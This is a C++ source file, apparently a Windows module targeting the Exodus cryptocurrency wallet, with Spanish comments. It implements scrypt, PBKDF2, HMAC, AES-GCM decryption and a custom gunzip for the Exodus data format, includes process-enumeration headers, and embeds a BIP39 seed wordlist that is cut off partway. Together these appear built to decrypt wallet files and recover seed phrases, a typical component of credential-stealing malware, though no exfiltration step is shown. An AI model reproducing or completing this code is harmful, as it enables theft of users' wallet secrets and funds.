#include "exodus.h"
#include "minijson.h"
#include "../utils/str.h"
#include <windows.h>
#include <tlhelp32.h>
#include <bcrypt.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstring>
#include <set>

namespace fs = std::filesystem;

// ================= utilidades =================
static std::string XEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static bool XHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool XIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static bool XRead(const std::string& p, std::vector<uint8_t>& out, size_t cap) {
    out.clear();
    std::ifstream f(p, std::ios::binary);
    if (!f) return false;
    std::string t((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (t.empty()) return false;
    size_t n = t.size() > cap ? cap : t.size();
    out.assign(t.begin(), t.begin() + n);
    return true;
}
static std::string XHex(const uint8_t* d, size_t n) {
    static const char* H = "0123456789abcdef";
    std::string o;
    o.reserve(n * 2);
    for (size_t i = 0; i < n; i++) { o += H[d[i] >> 4]; o += H[d[i] & 15]; }
    return o;
}
static uint32_t XBe32(const uint8_t* p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | p[3];
}

// ================= SHA256 =================
struct XSha256 {
    static const size_t kBlock = 64, kOut = 32;
    uint32_t h[8]; uint64_t tot; uint8_t buf[64]; size_t bl;
    static uint32_t R(uint32_t x, int n) { return (x >> n) | (x << (32 - n)); }
    XSha256() { init(); }
    void init() {
        static const uint32_t I[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,
                                      0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
        memcpy(h, I, sizeof(h)); tot = 0; bl = 0;
    }
    void comp(const uint8_t* p) {
        static const uint32_t K[64] = {
            0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
            0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
            0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
            0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
            0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
            0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
            0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
            0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2};
        uint32_t w[64];
        for (int i = 0; i < 16; i++)
            w[i] = ((uint32_t)p[4*i]<<24)|((uint32_t)p[4*i+1]<<16)|((uint32_t)p[4*i+2]<<8)|p[4*i+3];
        for (int i = 16; i < 64; i++) {
            uint32_t s0 = R(w[i-15],7)^R(w[i-15],18)^(w[i-15]>>3);
            uint32_t s1 = R(w[i-2],17)^R(w[i-2],19)^(w[i-2]>>10);
            w[i] = w[i-16]+s0+w[i-7]+s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (int i = 0; i < 64; i++) {
            uint32_t S1 = R(e,6)^R(e,11)^R(e,25);
            uint32_t ch = (e&f)^(~e&g);
            uint32_t t1 = hh+S1+ch+K[i]+w[i];
            uint32_t S0 = R(a,2)^R(a,13)^R(a,22);
            uint32_t mj = (a&b)^(a&c)^(b&c);
            uint32_t t2 = S0+mj;
            hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
        }
        h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
    }
    void update(const uint8_t* d, size_t n) {
        tot += n;
        while (n) {
            size_t t = 64 - bl;
            if (t > n) t = n;
            memcpy(buf + bl, d, t);
            bl += t; d += t; n -= t;
            if (bl == 64) { comp(buf); bl = 0; }
        }
    }
    void final(uint8_t* o) {
        uint64_t bits = tot * 8;
        uint8_t one = 0x80;
        update(&one, 1);
        uint8_t z = 0;
        while (bl != 56) update(&z, 1);
        uint8_t L[8];
        for (int i = 0; i < 8; i++) L[i] = (uint8_t)(bits >> (56 - 8*i));
        update(L, 8);
        for (int i = 0; i < 8; i++) {
            o[4*i]=(uint8_t)(h[i]>>24); o[4*i+1]=(uint8_t)(h[i]>>16);
            o[4*i+2]=(uint8_t)(h[i]>>8); o[4*i+3]=(uint8_t)h[i];
        }
    }
};

// ================= HMAC-SHA512 via CNG (sin tablas, misma lib ya linkeada) =================
static std::vector<uint8_t> XHmacSha512(const uint8_t* key, size_t klen,
                                        const uint8_t* msg, size_t mlen) {
    std::vector<uint8_t> out;
    wchar_t dbg[2] = {0};
    bool D = (GetEnvironmentVariableW(L"EXO_DBG", dbg, 2) > 0);
    BCRYPT_ALG_HANDLE hA = nullptr;
    LONG stO = BCryptOpenAlgorithmProvider(&hA, BCRYPT_SHA512_ALGORITHM,
                                           nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG);
    if (D) printf("[dbg] hmac-open=0x%08lX\n", (unsigned long)stO);
    if (BCRYPT_SUCCESS(stO)) {
        DWORD cb = 0, cbR = 0;
        LONG stG = BCryptGetProperty(hA, BCRYPT_HASH_LENGTH,
                                     (PUCHAR)&cb, sizeof(cb), &cbR, 0);
        if (D) printf("[dbg] hmac-getprop=0x%08lX cb=%lu\n",
                      (unsigned long)stG, (unsigned long)cb);
        if (BCRYPT_SUCCESS(stG) && cb > 0 && cb <= 128) {
            out.resize(cb);
            // one-shot: evita BCryptFinishHash (firma vieja en headers MinGW)
            LONG stH = BCryptHash(hA,
                                  (PUCHAR)(klen ? key : nullptr), (ULONG)klen,
                                  (PUCHAR)(mlen ? msg : nullptr), (ULONG)mlen,
                                  out.data(), (ULONG)out.size());
            if (D) printf("[dbg] hmac-hash1=0x%08lX\n", (unsigned long)stH);
            if (stH != 0) out.clear();
        }
        BCryptCloseAlgorithmProvider(hA, 0);
    }
    return out;
}

template<class H>
static std::vector<uint8_t> XHmac(const uint8_t* key, size_t klen,
                                  const uint8_t* msg, size_t mlen) {
    const size_t B = H::kBlock;
    uint8_t kb[128];
    memset(kb, 0, B);
    if (klen > B) {
        H h; h.update(key, klen);
        uint8_t d[64]; h.final(d);
        memcpy(kb, d, H::kOut);
    } else if (klen) {
        memcpy(kb, key, klen);
    }
    uint8_t ip[128], op[128];
    for (size_t i = 0; i < B; i++) { ip[i] = kb[i] ^ 0x36; op[i] = kb[i] ^ 0x5c; }
    H hi; hi.update(ip, B); hi.update(msg, mlen);
    uint8_t inner[64]; hi.final(inner);
    H ho; ho.update(op, B); ho.update(inner, H::kOut);
    uint8_t out[64]; ho.final(out);
    return std::vector<uint8_t>(out, out + H::kOut);
}

template<class H>
static std::vector<uint8_t> XPbkdf2(const uint8_t* pw, size_t pwlen,
                                    const uint8_t* salt, size_t slen,
                                    uint32_t iter, size_t dklen) {
    std::vector<uint8_t> dk;
    dk.reserve(dklen);
    uint32_t blocks = (uint32_t)((dklen + H::kOut - 1) / H::kOut);
    std::vector<uint8_t> msg;
    msg.resize(slen + 4);
    if (slen) memcpy(msg.data(), salt, slen);
    for (uint32_t b = 1; b <= blocks; b++) {
        msg[slen]=(uint8_t)(b>>24); msg[slen+1]=(uint8_t)(b>>16);
        msg[slen+2]=(uint8_t)(b>>8); msg[slen+3]=(uint8_t)b;
        std::vector<uint8_t> U = XHmac<H>(pw, pwlen, msg.data(), msg.size());
        std::vector<uint8_t> T = U;
        for (uint32_t i = 1; i < iter; i++) {
            U = XHmac<H>(pw, pwlen, U.data(), U.size());
            for (size_t j = 0; j < T.size(); j++) T[j] ^= U[j];
        }
        dk.insert(dk.end(), T.begin(), T.end());
    }
    dk.resize(dklen);
    return dk;
}

// ================= Salsa20/8 + scrypt (RFC 7914) =================
static inline uint32_t XRotl(uint32_t x, int n) { return (x << n) | (x >> (32 - n)); }
static void XSalsa208(uint32_t B[16]) {
    uint32_t x[16];
    for (int i = 0; i < 16; i++) x[i] = B[i];
    for (int i = 0; i < 8; i += 2) {
        x[ 4]^=XRotl(x[ 0]+x[12], 7); x[ 8]^=XRotl(x[ 4]+x[ 0], 9);
        x[12]^=XRotl(x[ 8]+x[ 4],13); x[ 0]^=XRotl(x[12]+x[ 8],18);
        x[ 9]^=XRotl(x[ 5]+x[ 1], 7); x[13]^=XRotl(x[ 9]+x[ 5], 9);
        x[ 1]^=XRotl(x[13]+x[ 9],13); x[ 5]^=XRotl(x[ 1]+x[13],18);
        x[14]^=XRotl(x[10]+x[ 6], 7); x[ 2]^=XRotl(x[14]+x[10], 9);
        x[ 6]^=XRotl(x[ 2]+x[14],13); x[10]^=XRotl(x[ 6]+x[ 2],18);
        x[ 3]^=XRotl(x[15]+x[11], 7); x[ 7]^=XRotl(x[ 3]+x[15], 9);
        x[11]^=XRotl(x[ 7]+x[ 3],13); x[15]^=XRotl(x[11]+x[ 7],18);
        x[ 1]^=XRotl(x[ 0]+x[ 3], 7); x[ 2]^=XRotl(x[ 1]+x[ 0], 9);
        x[ 3]^=XRotl(x[ 2]+x[ 1],13); x[ 0]^=XRotl(x[ 3]+x[ 2],18);
        x[ 6]^=XRotl(x[ 5]+x[ 4], 7); x[ 7]^=XRotl(x[ 6]+x[ 5], 9);
        x[ 4]^=XRotl(x[ 7]+x[ 6],13); x[ 5]^=XRotl(x[ 4]+x[ 7],18);
        x[11]^=XRotl(x[10]+x[ 9], 7); x[ 8]^=XRotl(x[11]+x[10], 9);
        x[ 9]^=XRotl(x[ 8]+x[11],13); x[10]^=XRotl(x[ 9]+x[ 8],18);
        x[12]^=XRotl(x[15]+x[14], 7); x[13]^=XRotl(x[12]+x[15], 9);
        x[14]^=XRotl(x[13]+x[12],13); x[15]^=XRotl(x[14]+x[13],18);
    }
    for (int i = 0; i < 16; i++) B[i] += x[i];
}
static void XBlockMix(const uint32_t* in, uint32_t* out, uint32_t* t, uint32_t r) {
    for (int i = 0; i < 16; i++) t[i] = in[(2*r-1)*16+i];
    for (uint32_t i = 0; i < 2*r; i++) {
        for (int j = 0; j < 16; j++) t[j] ^= in[i*16+j];
        XSalsa208(t);
        uint32_t dst = (i & 1) ? (r + i/2) : (i/2);
        memcpy(out + dst*16, t, 64);
    }
}
static inline uint32_t XLe32(const uint8_t* p) {
    return (uint32_t)p[0]|((uint32_t)p[1]<<8)|((uint32_t)p[2]<<16)|((uint32_t)p[3]<<24);
}
static inline void XPut32(uint8_t* p, uint32_t v) {
    p[0]=(uint8_t)v; p[1]=(uint8_t)(v>>8); p[2]=(uint8_t)(v>>16); p[3]=(uint8_t)(v>>24);
}
static bool XScrypt(const uint8_t* pw, size_t pwlen, const uint8_t* salt, size_t slen,
                    uint64_t N, uint32_t r, uint32_t p, uint8_t* dk, size_t dklen) {
    if (!N || (N & (N-1)) || !r || !p || r > 16 || p > 16 || !dklen) return false;
    size_t Blen = (size_t)128 * r * p;
    std::vector<uint8_t> B = XPbkdf2<XSha256>(pw, pwlen, salt, slen, 1, Blen);
    size_t U = (size_t)32 * r;
    std::vector<uint32_t> V;
    try { V.resize(U * (size_t)N); } catch (...) { return false; }
    std::vector<uint32_t> X(U), Y(U), T(U);
    uint64_t mask = N - 1;
    for (uint32_t i = 0; i < p; i++) {
        uint8_t* Bi = B.data() + (size_t)i * 128 * r;
        for (size_t j = 0; j < U; j++) X[j] = XLe32(Bi + 4*j);
        for (uint64_t k = 0; k < N; k++) {
            memcpy(&V[k*U], X.data(), U*4);
            XBlockMix(X.data(), Y.data(), T.data(), r);
            X.swap(Y);
        }
        for (uint64_t k = 0; k < N; k++) {
            uint64_t j = X[(2*r-1)*16] & mask;
            for (size_t q = 0; q < U; q++) T[q] = X[q] ^ V[j*U+q];
            XBlockMix(T.data(), Y.data(), X.data(), r);
            X.swap(Y);
        }
        for (size_t j = 0; j < U; j++) XPut32(Bi + 4*j, X[j]);
    }
    std::vector<uint8_t> D = XPbkdf2<XSha256>(pw, pwlen, B.data(), B.size(), 1, dklen);
    memcpy(dk, D.data(), dklen);
    return true;
}

// ================= AES-GCM raw (BCrypt, misma primitiva que utils/crypto) =================
static bool XAesGcmRaw(const std::vector<uint8_t>& key,
                       const uint8_t* iv, size_t ivn,
                       const uint8_t* tag, size_t tagn,
                       const uint8_t* ct, size_t ctn,
                       std::vector<uint8_t>& out) {
    out.clear();
    if (key.size() != 32 || ivn != 12 || tagn != 16) return false;
    BCRYPT_ALG_HANDLE hA = nullptr;
    BCRYPT_KEY_HANDLE hK = nullptr;
    bool ok = false;
    if (BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hA, BCRYPT_AES_ALGORITHM, nullptr, 0))) {
        if (BCRYPT_SUCCESS(BCryptSetProperty(hA, BCRYPT_CHAINING_MODE,
                                             (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                                             sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) {
            if (BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(hA, &hK, nullptr, 0,
                                                          (PUCHAR)key.data(),
                                                          (ULONG)key.size(), 0))) {
                BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
                BCRYPT_INIT_AUTH_MODE_INFO(ai);
                ai.pbNonce = (PUCHAR)iv;
                ai.cbNonce = (ULONG)ivn;
                ai.pbTag = (PUCHAR)tag;
                ai.cbTag = (ULONG)tagn;
                PUCHAR pCt = ctn ? (PUCHAR)ct : nullptr;
                ULONG need = 0;
                if (BCRYPT_SUCCESS(BCryptDecrypt(hK, pCt, (ULONG)ctn, &ai,
                                                 nullptr, 0, nullptr, 0, &need, 0))) {
                    out.resize(need ? need : 0);
                    ULONG got = 0;
                    if (BCRYPT_SUCCESS(BCryptDecrypt(hK, pCt, (ULONG)ctn, &ai,
                                                     nullptr, 0,
                                                     need ? out.data() : nullptr,
                                                     need, &got, 0))) {
                        out.resize(got);
                        ok = true;
                    }
                }
                BCryptDestroyKey(hK);
            }
        }
        BCryptCloseAlgorithmProvider(hA, 0);
    }
    return ok;
}

// ================= inflate (DEFLATE) + gunzip =================
struct XBitRd {
    const uint8_t* p; size_t n, i;
    uint32_t b; int k;
    XBitRd(const uint8_t* d, size_t s) : p(d), n(s), i(0), b(0), k(0) {}
    bool need(int m) {
        while (k < m) {
            if (i >= n) return false;
            b |= (uint32_t)p[i++] << k;
            k += 8;
        }
        return true;
    }
    uint32_t get(int m) {
        if (!need(m)) return 0;
        uint32_t v = (m >= 32) ? b : (b & ((m == 0) ? 0u : (((1u << m) - 1u))));
        b >>= m; k -= m;
        return v;
    }
};
struct XHuff {
    uint16_t cnt[16]; uint16_t base[16]; uint16_t sym[320];
    XHuff() { memset(cnt, 0, sizeof(cnt)); memset(base, 0, sizeof(base)); }
};
static bool XHuffBuild(XHuff& h, const uint8_t* lens, int n) {
    for (int i = 0; i < n; i++) {
        if (lens[i] >= 16) return false;
        if (lens[i]) h.cnt[lens[i]]++;
    }
    h.base[1] = 0;
    for (int l = 2; l < 16; l++) h.base[l] = h.base[l-1] + h.cnt[l-1];
    uint16_t nxt[16];
    memcpy(nxt, h.base, sizeof(nxt));
    for (int i = 0; i < n; i++) {
        if (lens[i]) {
            if (nxt[lens[i]] >= 320) return false;
            h.sym[nxt[lens[i]]++] = (uint16_t)i;
        }
    }
    return true;
}
static int XHuffDec(XHuff& h, XBitRd& br) {
    uint32_t code = 0, first = 0;
    uint32_t idx = 0;
    for (int len = 1; len < 16; len++) {
        if (!br.need(1)) return -1;
        code = (code << 1) | br.get(1);
        uint32_t c = h.cnt[len];
        if (code - first < c) return h.sym[idx + (code - first)];
        idx += c;
        first = (first + c) << 1;
    }
    return -1;
}
static bool XInflate(const uint8_t* in, size_t nin, std::vector<uint8_t>& out) {
    out.clear();
    XBitRd br(in, nin);
    static const uint16_t kLenB[29] = {3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,
                                       67,83,99,115,131,163,195,227,258};
    static const uint8_t kLenE[29] = {0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0};
    static const uint16_t kDistB[30] = {1,2,3,4,5,7,9,13,17,25,33,49,65,97,129,193,257,385,513,
                                        769,1025,1537,2049,3073,4097,6145,8193,12289,16385,24577};
    static const uint8_t kDistE[30] = {0,0,0,0,1,1,2,2,3,3,4,4,5,5,6,6,7,7,8,8,9,9,10,10,11,11,12,12,13,13};
    const size_t kCap = 64 * 1024 * 1024;
    for (;;) {
        if (!br.need(3)) return false;
        uint32_t fin = br.get(1);
        uint32_t typ = br.get(2);
        if (typ == 3) return false;
        if (typ == 0) {
            br.b = 0; br.k = 0;
            if (br.i + 4 > nin) return false;
            uint16_t len = (uint16_t)(br.p[br.i] | (br.p[br.i+1] << 8));
            uint16_t nl = (uint16_t)(br.p[br.i+2] | (br.p[br.i+3] << 8));
            br.i += 4;
            if ((uint16_t)(len + nl) != 0xFFFF) return false;
            if (br.i + len > nin || out.size() + len > kCap) return false;
            out.insert(out.end(), br.p + br.i, br.p + br.i + len);
            br.i += len;
        } else {
            XHuff lit, dst;
            if (typ == 1) {
                uint8_t ll[288], dl[32];
                for (int i = 0; i < 288; i++) ll[i] = (i < 144) ? 8 : (i < 256 ? 9 : (i < 280 ? 7 : 8));
                for (int i = 0; i < 32; i++) dl[i] = 5;
                if (!XHuffBuild(lit, ll, 288) || !XHuffBuild(dst, dl, 32)) return false;
            } else {
                if (!br.need(14)) return false;
                int hlit = (int)br.get(5) + 257;
                int hdist = (int)br.get(5) + 1;
                int hclen = (int)br.get(4) + 4;
                if (hlit > 288 || hdist > 32) return false;
                static const uint8_t kOrd[19] = {16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15};
                uint8_t cl[19] = {0};
                for (int i = 0; i < hclen; i++) {
                    if (!br.need(3)) return false;
                    cl[kOrd[i]] = (uint8_t)br.get(3);
                }
                XHuff pre;
                if (!XHuffBuild(pre, cl, 19)) return false;
                uint8_t ll[288] = {0}, dl[32] = {0};
                int total = hlit + hdist, pos = 0, prev = 0;
                while (pos < total) {
                    int s = XHuffDec(pre, br);
                    if (s < 0) return false;
                    if (s < 16) {
                        if (pos >= total) return false;
                        if (pos < hlit) ll[pos] = (uint8_t)s; else dl[pos - hlit] = (uint8_t)s;
                        prev = s; pos++;
                    } else if (s == 16) {
                        if (!pos || !br.need(2)) return false;
                        int rep = 3 + (int)br.get(2);
                        for (int r = 0; r < rep && pos < total; r++, pos++) {
                            if (pos < hlit) ll[pos] = (uint8_t)prev; else dl[pos - hlit] = (uint8_t)prev;
                        }
                    } else if (s == 17) {
                        if (!br.need(3)) return false;
                        int rep = 3 + (int)br.get(3);
                        for (int r = 0; r < rep && pos < total; r++, pos++) {
                            if (pos < hlit) ll[pos] = 0; else dl[pos - hlit] = 0;
                        }
                        prev = 0;
                    } else {
                        if (!br.need(7)) return false;
                        int rep = 11 + (int)br.get(7);
                        for (int r = 0; r < rep && pos < total; r++, pos++) {
                            if (pos < hlit) ll[pos] = 0; else dl[pos - hlit] = 0;
                        }
                        prev = 0;
                    }
                }
                if (ll[256] == 0) return false;
                if (!XHuffBuild(lit, ll, hlit) || !XHuffBuild(dst, dl, hdist)) return false;
            }
            for (;;) {
                int s = XHuffDec(lit, br);
                if (s < 0) return false;
                if (s < 256) {
                    if (out.size() >= kCap) return false;
                    out.push_back((uint8_t)s);
                } else if (s == 256) {
                    break;
                } else {
                    int li = s - 257;
                    if (li < 0 || li >= 29) return false;
                    size_t len = kLenB[li] + (kLenE[li] ? br.get(kLenE[li]) : 0);
                    int d = XHuffDec(dst, br);
                    if (d < 0 || d >= 30) return false;
                    size_t dist = kDistB[d] + (kDistE[d] ? br.get(kDistE[d]) : 0);
                    if (!dist || dist > out.size() || out.size() + len > kCap) return false;
                    size_t from = out.size() - dist;
                    for (size_t q = 0; q < len; q++) out.push_back(out[from + q]);
                }
            }
        }
        if (fin) return true;
    }
}
static bool XGunzip(const std::vector<uint8_t>& in, std::vector<uint8_t>& out);
static bool XGunzipFramed(const std::vector<uint8_t>& in, std::vector<uint8_t>& out) {
    // Exodus antepone u32be(len) al gzip; resto del buffer es padding
    out.clear();
    if (in.size() >= 4) {
        uint32_t L = XBe32(in.data());
        if (L > 0 && L <= in.size() - 4) {
            std::vector<uint8_t> seg(in.begin() + 4, in.begin() + 4 + L);
            if (XGunzip(seg, out) && !out.empty()) return true;
            out.clear();
        }
    }
    if (XGunzip(in, out) && !out.empty()) return true;
    out.clear();
    return false;
}
static bool XGunzip(const std::vector<uint8_t>& in, std::vector<uint8_t>& out) {
    out.clear();
    if (in.size() < 18) return false;
    if (in[0] != 0x1f || in[1] != 0x8b || in[2] != 8) return false;
    uint8_t flg = in[3];
    size_t p = 10;
    if (flg & 0x04) {
        if (p + 2 > in.size()) return false;
        p += 2 + (in[p] | (in[p+1] << 8));
    }
    if (flg & 0x08) { while (p < in.size() && in[p]) p++; p++; }
    if (flg & 0x10) { while (p < in.size() && in[p]) p++; p++; }
    if (flg & 0x02) p += 2;
    if (p >= in.size()) return false;
    return XInflate(in.data() + p, in.size() - p, out);
}

// ================= BIP39 (tabla completa 2048) =================
static const char* kBip39[] = {
"abandon","ability","able","about","above","absent","absorb","abstract",
"absurd","abuse","access","accident","account","accuse","achieve","acid",
"acoustic","acquire","across","act","action","actor","actress","actual",
"adapt","add","addict","address","adjust","admit","adult","advance",
"advice","aerobic","affair","afford","afraid","again","age","agent",
"agree","ahead","aim","air","airport","aisle","alarm","album",
"alcohol","alert","alien","all","alley","allow","almost","alone",
"alpha","already","also","alter","always","amateur","amazing","among",
"amount","amused","analyst","anchor","ancient","anger","angle","angry",
"animal","ankle","announce","annual","another","answer","antenna","antique",
"anxiety","any","apart","apology","appear","apple","approve","april",
"arch","arctic","area","arena","argue","arm","armed","armor",
"army","around","arrange","arrest","arrive","arrow","art","artefact",
"artist","artwork","ask","aspect","assault","asset","assist","assume",
"asthma","athlete","atom","attack","attend","attitude","attract","auction",
"audit","august","aunt","author","auto","autumn","average","avocado",
"avoid","awake","aware","away","awesome","awful","awkward","axis",
"baby","bachelor","bacon","badge","bag","balance","balcony","ball",
"bamboo","banana","banner","bar","barely","bargain","barrel","base",
"basic","basket","battle","beach","bean","beauty","because","become",
"beef","before","begin","behave","behind","believe","below","belt",
"bench","benefit","best","betray","better","between","beyond","bicycle",
"bid","bike","bind","biology","bird","birth","bitter","black",
"blade","blame","blanket","blast","bleak","bless","blind","blood",
"blossom","blouse","blue","blur","blush","board","boat","body",
"boil","bomb","bone","bonus","book","boost","border","boring",
"borrow","boss","bottom","bounce","box","boy","bracket","brain",
"brand","brass","brave","bread","breeze","brick","bridge","brief",
"bright","bring","brisk","broccoli","broken","bronze","broom","brother",
"brown","brush","bubble","buddy","budget","buffalo","build","bulb",
"bulk","bullet","bundle","bunker","burden","burger","burst","bus",
"business","busy","butter","buyer","buzz","cabbage","cabin","cable",
"cactus","cage","cake","call","calm","camera","camp","can",
"canal","cancel","candy","cannon","canoe","canvas","canyon","capable",
"capital","captain","car","carbon","card","cargo","carpet","carry",
"cart","case","cash","casino","castle","casual","cat","catalog",
"catch","category","cattle","caught","cause","caution","cave","ceiling",
"celery","cement","census","century","cereal","certain","chair","chalk",
"champion","change","chaos","chapter","charge","chase","chat","cheap",
"check","cheese","chef","cherry","chest","chicken","chief","child",
"chimney","choice","choose","chronic","chuckle","chunk","churn","cigar",
"cinnamon","circle","citizen","city","civil","claim","clap","clarify",
"claw","clay","clean","clerk","clever","click","client","cliff",
"climb","clinic","clip","clock","clog","close","cloth","cloud",
"clown","club","clump","cluster","clutch","coach","coast","coconut",
"code","coffee","coil","coin","collect","color","column","combine",
"come","comfort","comic","common","company","concert","conduct","confirm",
"congress","connect","consider","control","convince","cook","cool","copper",
"copy","coral","core","corn","correct","cost","cotton","couch",
"country","couple","course","cousin","cover","coyote","crack","cradle",
"craft","cram","crane","crash","crater","crawl","crazy","cream",
"credit","creek","crew","cricket","crime","crisp","critic","crop",
"cross","crouch","crowd","crucial","cruel","cruise","crumble","crunch",
"crush","cry","crystal","cube","culture","cup","cupboard","curious",
"current","curtain","curve","cushion","custom","cute","cycle","dad",
"damage","damp","dance","danger","daring","dash","daughter","dawn",
"day","deal","debate","debris","decade","december","decide","decline",
"decorate","decrease","deer","defense","define","defy","degree","delay",
"deliver","demand","demise","denial","dentist","deny","depart","depend",
"deposit","depth","deputy","derive","describe","desert","design","desk",
"despair","destroy","detail","detect","develop","device","devote","diagram",
"dial","diamond","diary","dice","diesel","diet","differ","digital",
"dignity","dilemma","dinner","dinosaur","direct","dirt","disagree","discover",
"disease","dish","dismiss","disorder","display","distance","divert","divide",
"divorce","dizzy","doctor","document","dog","doll","dolphin","domain",
"donate","donkey","donor","door","dose","double","dove","draft",
"dragon","drama","drastic","draw","dream","dress","drift","drill",
"drink","drip","drive","drop","drum","dry","duck","dumb",
"dune","during","dust","dutch","duty","dwarf","dynamic","eager",
"eagle","early","earn","earth","easily","east","easy","echo",
"ecology","economy","edge","edit","educate","effort","egg","eight",
"either","elbow","elder","electric","elegant","element","elephant","elevator",
"elite","else","embark","embody","embrace","emerge","emotion","employ",
"empower","empty","enable","enact","end","endless","endorse","enemy",
"energy","enforce","engage","engine","enhance","enjoy","enlist","enough",
"enrich","enroll","ensure","enter","entire","entry","envelope","episode",
"equal","equip","era","erase","erode","erosion","error","erupt",
"escape","essay","essence","estate","eternal","ethics","evidence","evil",
"evoke","evolve","exact","example","excess","exchange","excite","exclude",
"excuse","execute","exercise","exhaust","exhibit","exile","exist","exit",
"exotic","expand","expect","expire","explain","expose","express","extend",
"extra","eye","eyebrow","fabric","face","faculty","fade","faint",
"faith","fall","false","fame","family","famous","fan","fancy",
"fantasy","farm","fashion","fat","fatal","father","fatigue","fault",
"favorite","feature","february","federal","fee","feed","feel","female",
"fence","festival","fetch","fever","few","fiber","fiction","field",
"figure","file","film","filter","final","find","fine","finger",
"finish","fire","firm","first","fiscal","fish","fit","fitness",
"fix","flag","flame","flash","flat","flavor","flee","flight",
"flip","float","flock","floor","flower","fluid","flush","fly",
"foam","focus","fog","foil","fold","follow","food","foot",
"force","forest","forget","fork","fortune","forum","forward","fossil",
"foster","found","fox","fragile","frame","frequent","fresh","friend",
"fringe","frog","front","frost","frown","frozen","fruit","fuel",
"fun","funny","furnace","fury","future","gadget","gain","galaxy",
"gallery","game","gap","garage","garbage","garden","garlic","garment",
"gas","gasp","gate","gather","gauge","gaze","general","genius",
"genre","gentle","genuine","gesture","ghost","giant","gift","giggle",
"ginger","giraffe","girl","give","glad","glance","glare","glass",
"glide","glimpse","globe","gloom","glory","glove","glow","glue",
"goat","goddess","gold","good","goose","gorilla","gospel","gossip",
"govern","gown","grab","grace","grain","grant","grape","grass",
"gravity","great","green","grid","grief","grit","grocery","group",
"grow","grunt","guard","guess","guide","guilt","guitar","gun",
"gym","habit","hair","half","hammer","hamster","hand","happy",
"harbor","hard","harsh","harvest","hat","have","hawk","hazard",
"head","health","heart","heavy","hedgehog","height","hello","helmet",
"help","hen","hero","hidden","high","hill","hint","hip",
"hire","history","hobby","hockey","hold","hole","holiday","hollow",
"home","honey","hood","hope","horn","horror","horse","hospital",
"host","hotel","hour","hover","hub","huge","human","humble",
"humor","hundred","hungry","hunt","hurdle","hurry","hurt","husband",
"hybrid","ice","icon","idea","identify","idle","ignore","ill",
"illegal","illness","image","imitate","immense","immune","impact","impose",
"improve","impulse","inch","include","income","increase","index","indicate",
"indoor","industry","infant","inflict","inform","inhale","inherit","initial",
"inject","injury","inmate","inner","innocent","input","inquiry","insane",
"insect","inside","inspire","install","intact","interest","into","invest",
"invite","involve","iron","island","isolate","issue","item","ivory",
"jacket","jaguar","jar","jazz","jealous","jeans","jelly","jewel",
"job","join","joke","journey","joy","judge","juice","jump",
"jungle","junior","junk","just","kangaroo","keen","keep","ketchup",
"key","kick","kid","kidney","kind","kingdom","kiss","kit",
"kitchen","kite","kitten","kiwi","knee","knife","knock","know",
"lab","label","labor","ladder","lady","lake","lamp","language",
"laptop","large","later","latin","laugh","laundry","lava","law",
"lawn","lawsuit","layer","lazy","leader","leaf","learn","leave",
"lecture","left","leg","legal","legend","leisure","lemon","lend",
"length","lens","leopard","lesson","letter","level","liar","liberty",
"library","license","life","lift","light","like","limb","limit",
"link","lion","liquid","list","little","live","lizard","load",
"loan","lobster","local","lock","logic","lonely","long","loop",
"lottery","loud","lounge","love","loyal","lucky","luggage","lumber",
"lunar","lunch","luxury","lyrics","machine","mad","magic","magnet",
"maid","mail","main","major","make","mammal","man","manage",
"mandate","mango","mansion","manual","maple","marble","march","margin",
"marine","market","marriage","mask","mass","master","match","material",
"math","matrix","matter","maximum","maze","meadow","mean","measure",
"meat","mechanic","medal","media","melody","melt","member","memory",
"mention","menu","mercy","merge","merit","merry","mesh","message",
"metal","method","middle","midnight","milk","million","mimic","mind",
"minimum","minor","minute","miracle","mirror","misery","miss","mistake",
"mix","mixed","mixture","mobile","model","modify","mom","moment",
"monitor","monkey","monster","month","moon","moral","more","morning",
